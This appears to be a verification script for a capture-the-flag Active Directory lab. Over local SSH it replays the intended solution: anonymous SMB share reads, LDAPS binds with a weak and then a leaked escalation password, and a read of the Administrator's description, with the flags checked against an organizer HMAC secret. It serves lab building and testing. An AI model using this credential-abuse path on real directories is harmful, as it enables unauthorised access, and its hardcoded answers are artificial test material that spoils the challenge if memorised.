#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH) for every step.
set -euo pipefail
FLAG_PREFIX="${FLAG_PREFIX:-HLC}"
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2213
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
WEAK_USER="r.chen"
WEAK_PASSWORD="Winter2026!"
ESCALATION_USER="svc-helpdesk-lead"
ESCALATION_PASSWORD="Triage-OnCall-2024!"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'domainzero-intermediate-domainedge:$n'.encode(), hashlib.sha256).hexdigest()
print(f'$FLAG_PREFIX{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

SSH "command -v smbclient >/dev/null 2>&1 || sudo apt-get install -y -qq smbclient >/dev/null 2>&1"

echo "== Flag 1-3: anonymous reception share =="
SSH "smbclient -N //localhost/reception -c 'get welcome.txt /tmp/welcome.txt; get employee-list.txt /tmp/emp.txt; get it-policy.txt /tmp/policy.txt'" >/dev/null
F1=$(SSH "grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" /tmp/welcome.txt")
check 1 "$F1"
F2=$(SSH "grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" /tmp/emp.txt")
check 2 "$F2"
F3=$(SSH "grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" /tmp/policy.txt")
check 3 "$F3"

echo "== Flag 4: authenticated LDAPS bind as the weak-password account (password-spray target) =="
F4=$(SSH "LDAPTLS_REQCERT=never ldapsearch -x -H ldaps://localhost -D 'CN=${WEAK_USER},CN=Users,DC=domainzero,DC=local' -w '${WEAK_PASSWORD}' -b 'CN=${WEAK_USER},CN=Users,DC=domainzero,DC=local' description" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 4 "$F4"

echo "== Flag 5-6: hr-confidential share, gated on the weak account =="
SSH "smbclient -U '${WEAK_USER}%${WEAK_PASSWORD}' //localhost/hr-confidential -c 'get readme.txt /tmp/hr-readme.txt; get escalation-note.txt /tmp/hr-esc.txt'" >/dev/null
F5=$(SSH "grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" /tmp/hr-readme.txt")
check 5 "$F5"
F6=$(SSH "grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" /tmp/hr-esc.txt")
check 6 "$F6"

echo "== Flag 7-8: it-admin-drop share, gated on the escalation account leaked above =="
SSH "smbclient -U '${ESCALATION_USER}%${ESCALATION_PASSWORD}' //localhost/it-admin-drop -c 'get readme.txt /tmp/admin-readme.txt; get handoff-notes.txt /tmp/admin-handoff.txt'" >/dev/null
F7=$(SSH "grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" /tmp/admin-readme.txt")
check 7 "$F7"
F8=$(SSH "grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" /tmp/admin-handoff.txt")
check 8 "$F8"

echo "== Flag 9: the escalation account's own LDAP description =="
F9=$(SSH "LDAPTLS_REQCERT=never ldapsearch -x -H ldaps://localhost -D 'CN=${ESCALATION_USER},CN=Users,DC=domainzero,DC=local' -w '${ESCALATION_PASSWORD}' -b 'CN=${ESCALATION_USER},CN=Users,DC=domainzero,DC=local' description" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 9 "$F9"

echo "== Flag 10: Administrator's own LDAP description, readable under AD's default ACLs =="
F10=$(SSH "LDAPTLS_REQCERT=never ldapsearch -x -H ldaps://localhost -D 'CN=${WEAK_USER},CN=Users,DC=domainzero,DC=local' -w '${WEAK_PASSWORD}' -b 'CN=Administrator,CN=Users,DC=domainzero,DC=local' description" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 10 "$F10"

echo
echo "All 10 flags verified end-to-end."
